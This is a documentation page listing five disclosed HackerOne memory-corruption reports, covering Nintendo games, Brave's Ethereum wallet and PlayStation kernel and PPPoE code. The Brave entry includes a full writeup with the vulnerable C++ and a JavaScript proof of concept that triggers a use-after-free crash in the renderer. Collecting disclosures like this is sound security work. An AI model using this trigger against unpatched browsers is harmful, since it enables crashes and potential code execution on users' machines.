---
title: "Memory Corruption"
description: "5 disclosed Memory Corruption reports."
sidebar:
  order: 11
  badge:
    text: "5"
---

**5** disclosed reports classified as **Memory Corruption**.

Severity breakdown: <span class="sev sev-critical">critical</span> 2 · <span class="sev sev-high">high</span> 3

### [[MK8DX] Improper ranking/replay file parsing](https://hackerone.com/reports/1813453)

<span class="sev sev-critical">critical</span> **Nintendo** by crazy_man123 · HackerOne · disclosed 2025-07-06

The vulnerability in the Mario Kart 8 Deluxe game involved improper ranking and replay file parsing. This allowed for potential exploitation, leading to potentially unintended consequences.

---

### [UAF on JSEthereumProvider](https://hackerone.com/reports/1977252)

<span class="sev sev-critical">critical</span> **Brave Software** by nick0ve · $3,000 · HackerOne · disclosed 2023-10-11

A UAF (Use After Free) vulnerability was discovered in the renderer implementation of the Ethereum wallet. This vulnerability allowed an attacker to trigger a crash in the renderer process and potentially execute arbitrary code.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
There is a UAF (Use After Free) vulnerability in the renderer implementation of the Ethereum wallet.

When the Ethereum wallet is connected, every V8 render gets this piece of code installed, creating a new object ethereum accessible from V8. You can find the code here: https://github.com/brave/brave-core/blob/45c6649a124dd8d0ffb19ca6f7047bebb6e6da2c/components/brave_wallet/renderer/js_ethereum_provider.cc#L163-L164

I will highlight some parts of the JSEthereumProvider::Install function that show the bug:

ʼʼʼcpp
// 1. Create a new handle to JSEthereumProvider and convert it to a v8::Object
gin::Handle<JSEthereumProvider> provider =
    gin::CreateHandle(isolate, new JSEthereumProvider(render_frame));
if (provider.IsEmpty()) {
  return;
}
v8::Local<v8::Value> provider_value = provider.ToV8();
v8::Local<v8::Object> provider_object =
    provider_value->ToObject(context).ToLocalChecked();

// 2. Create a v8::Proxy for the provider
if (!v8::Proxy::New(context, provider_object, ethereum_proxy_handler_obj)
         .ToLocal(&ethereum_proxy)) {
  // Error handling
}

// 3. Expose it through window.ethereum
global
    ->Set(context, gin::StringToSymbol(isolate, kEthereum), ethereum_proxy)
    .Check();

// 4. Create a new v8::Object and make it accessible through ethereum._metamask
v8::Local<v8::Object> metamask_obj = v8::Object::New(isolate);
provider_object
    ->Set(context, gin::StringToSymbol(isolate, kMetaMask), metamask_obj)
    .Check();

// 5. [BUG] Set a new property called `IsUnlocked`, creating a new callback object bound to `base::Unretained(provider.get())`, making the wrong assumption that ethereum._metamask can never outlive ethereum
provider_object
    ->Set(context, gin::StringToSymbol(isolate, kIsUnlocked),
          gin::CreateFunctionTemplate(
              isolate, base::BindRepeating(&JSEthereumProvider::IsUnlocked,
                                           base::Unretained(provider.get())))
              ->GetFunction(context)
              .ToLocalChecked())
    .Check();
ʼʼʼ
The bug can be triggered through JavaScript with the following steps:

1. Get a reference to ethereum._metamask.
2. Delete the ethereum object, which deletes provider.get().
3. Call isUnlocked(), which will point to the deleted provider.get() pointer.

Here is a PoC (Proof of Concept) that can crash the renderer process:
ʼʼʼ
function triggerGC() {
  for (let i = 0; i < 100; i++) {
    let a = new Array(1000000);
  }
}

let uafObj = ethereum._metamask;
delete ethereum;
triggerGC();
console.log(await uafObj.isUnlocked());
ʼʼʼ

Will try to follow up with a full exploit to show code execution on the renderer process.

## Impact

Get code execution on the renderer process.
```

</details>

---

### [[Xenoblade Chronicles X: Definitive Edition] Buffer overflow in string escape function, multiplayer DoS](https://hackerone.com/reports/3048061)

<span class="sev sev-high">high</span> **Nintendo** by roccodev · HackerOne · disclosed 2025-05-15

A buffer overflow vulnerability was discovered in the string escape function of Xenoblade Chronicles X: Definitive Edition, which could have led to a denial-of-service (DoS) issue in the game's multiplayer mode.

---

### [sys_fsc2h_ctrl kernel stack free](https://hackerone.com/reports/2900606)

<span class="sev sev-high">high</span> **PlayStation** by theflow0 · $10,000 · HackerOne · disclosed 2025-04-18

The sys_fsc2h_ctrl kernel function can lead to a kernel stack free vulnerability. The vulnerability is caused by a race condition involving multiple threads accessing a local stack buffer. This could potentially result in a privilege escalation.

---

### [Remote vulnerabilities in spp](https://hackerone.com/reports/2177925)

<span class="sev sev-high">high</span> **PlayStation** by theflow0 · $12,500 · HackerOne · disclosed 2024-04-25 · CVE-2006-4304

A vulnerability was discovered in the spp (PPPoE) implementation on the PS4/PS5. The vulnerability could allow a malicious PPPoE server to cause a heap buffer overwrite and overread, potentially leading to denial-of-service or remote code execution in kernel context. The vulnerability was caused by insufficient input validation in the sppp_ipcp_RCR and sppp_pap_input functions.

---
